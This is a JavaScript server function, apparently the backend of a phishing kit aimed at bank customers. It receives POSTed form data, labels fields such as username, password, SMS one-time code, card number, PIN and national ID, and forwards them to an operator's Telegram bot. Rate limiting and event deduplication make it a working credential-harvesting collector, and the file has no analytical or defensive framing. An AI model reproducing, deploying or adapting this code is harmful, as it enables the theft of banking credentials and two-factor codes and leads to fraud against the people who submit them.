const MAX_TEXT = 3800;
const MAX_BODY = 60000;
const LIMITE = 30;
const VENTANA = 600;

const ETIQUETAS = {
  usuario: "👤 Usuario",
  clave: "🔑 Clave",
  codigo_sms: "📩 Código SMS",
  email: "📧 Email",
  telefono: "📱 Teléfono",
  dni: "🪪 DNI",
  tarjeta: "💳 Tarjeta",
  pin: "🔢 PIN",
};

const ALIAS = {
  username: "usuario",
  user: "usuario",
  password: "clave",
  pass: "clave",
  codigo: "codigo_sms",
  sms: "codigo_sms",
  otp: "codigo_sms",
  mail: "email",
  correo: "email",
  tel: "telefono",
  celular: "telefono",
  documento: "dni",
};

const META = new Set([
  "pagina", "origen", "page", "url", "source", "step", "sessionId", "eventId", "completo",
]);

const esc = (v) =>
  String(v).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" })[c]);

function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store",
    },
  });
}

function etiquetaPagina(payload) {
  const explicita = payload.pagina || payload.origen || payload.page;
  if (explicita) return String(explicita).toUpperCase().slice(0, 40);
  try {
    const u = new URL(payload.url || "");
    return (u.hostname + u.pathname).slice(0, 60);
  } catch {
    return "SIN ETIQUETA";
  }
}

function normalizar(obj, out = {}, nivel = 0) {
  if (nivel > 6) return out;
  for (const [k, v] of Object.entries(obj || {})) {
    if (v === null || v === undefined || v === "") continue;
    if (typeof v === "object" && !Array.isArray(v)) {
      normalizar(v, out, nivel + 1);
      continue;
    }
    const key = ALIAS[k] || k;
    if (out[key] === undefined) out[key] = Array.isArray(v) ? v.join(", ") : v;
  }
  return out;
}

function recortar(texto, max) {
  if (texto.length <= max) return texto;
  let corte = texto.lastIndexOf("\n", max - 40);
  if (corte < max / 2) corte = max - 40;
  let t = texto.slice(0, corte);
  const abiertas = (t.match(/<code>/g) || []).length - (t.match(/<\/code>/g) || []).length;
  if (abiertas > 0) t += "</code>";
  return t + "\n…";
}

function armarTexto(payload) {
  const datos = {
    ...normalizar(payload.acumulado),
    ...normalizar(payload.fields),
  };
  const planos = normalizar(payload);
  for (const [k, v] of Object.entries(planos)) {
    if (!META.has(k)) datos[k] = v;
  }

  const meta = [];
  if (payload.source) meta.push(`🌐 ${esc(payload.source)}`);
  if (payload.step) meta.push(`➡️ ${esc(payload.step)}`);
  if (payload.completo === true || payload.completo === "true") meta.push("✅ completo");

  const lineas = [`🏦 <b>${esc(etiquetaPagina(payload))}</b>`];
  if (meta.length) lineas.push(meta.join(" · "));

  for (const [k, etiqueta] of Object.entries(ETIQUETAS)) {
    if (datos[k]) lineas.push(`${etiqueta}: <code>${esc(datos[k])}</code>`);
    delete datos[k];
  }
  for (const [k, v] of Object.entries(datos)) {
    if (META.has(k)) continue;
    lineas.push(`${esc(k)}: <code>${esc(v)}</code>`);
  }

  if (lineas.length <= 1 + meta.length) lineas.push("\n⚠️ Petición vacía");

  let texto = lineas.join("\n");
  if (payload.sessionId) texto += `\n\n🆔 ${esc(payload.sessionId)}`;
  return recortar(texto, MAX_TEXT);
}

function leerCredenciales(env) {
  const token = env.TG_TOKEN || env.TELEGRAM_BOT_TOKEN || env.BOT_TOKEN;
  const chatId = env.TG_CHAT || env.TG_CHAT_ID || env.TELEGRAM_CHAT_ID || env.CHAT_ID;
  return token && chatId
    ? { token: String(token).trim(), chatId: String(chatId).trim() }
    : null;
}

async function enviarTelegram(env, texto) {
  const res = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: env.TG_CHAT_ID,
      text: texto,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    }),
  });

  if (!res.ok) {
    console.error("Telegram", res.status, await res.text().catch(() => ""));
    return false;
  }
  return true;
}

async function leerDatos(request) {
  const ct = (request.headers.get("Content-Type") || "").toLowerCase();

  if (ct.includes("application/json")) {
    try {
      const crudo = await request.text();
      if (!crudo || crudo.length > MAX_BODY) return null;
      const data = JSON.parse(crudo);
      if (data === null || typeof data !== "object" || Array.isArray(data)) return null;
      return data;
    } catch {
      return null;
    }
  }

  try {
    const fd = await request.formData();
    const out = {};
    for (const [k, v] of fd.entries()) {
      if (typeof v === "string") out[k] = v.slice(0, 1000);
    }
    return Object.keys(out).length ? out : null;
  } catch {
    return null;
  }
}

async function dedupe(env, eventId) {
  if (!env.KV || !eventId) return false;
  const clave = `ev:${eventId}`;
  try {
    if (await env.KV.get(clave)) return true;
    await env.KV.put(clave, "1", { expirationTtl: 3600 });
  } catch (e) {
    console.error("KV", e);
  }
  return false;
}

async function rateLimit(env, ip) {
  if (!env.KV || !ip) return false;
  const clave = `rl:${ip}`;
  try {
    const n = parseInt((await env.KV.get(clave)) || "0", 10);
    if (n >= LIMITE) return true;
    await env.KV.put(clave, String(n + 1), { expirationTtl: VENTANA });
  } catch (e) {
    console.error("KV", e);
  }
  return false;
}

export async function onRequestPost({ request, env }) {
  const cred = leerCredenciales(env);
  if (!cred) return json({ success: false, ok: false, motivo: "config" }, 500);

  const ip = request.headers.get("CF-Connecting-IP") || "";
  if (await rateLimit(env, ip))
    return json({ success: false, ok: false, motivo: "limite" }, 429);

  const data = await leerDatos(request);
  if (!data) return json({ success: false, ok: false, motivo: "datos" }, 400);

  const username = String(data.username ?? "").trim();
  if (username.length > 200)
    return json({ success: false, ok: false, motivo: "username_formato" }, 400);

  if (await dedupe(env, data.eventId))
    return json({ success: true, ok: true, username, duplicado: true }, 200);

  const enviado = await enviarTelegram(
    { TG_TOKEN: cred.token, TG_CHAT_ID: cred.chatId },
    armarTexto(data)
  );

  return enviado
    ? json({ success: true, ok: true, username }, 200)
    : json({ success: false, ok: false, motivo: "telegram" }, 502);
}

export async function onRequestGet() {
  return json({ success: false, ok: false, motivo: "metodo" }, 405);
}

export async function onRequestOptions() {
  return new Response(null, { status: 204 });
}
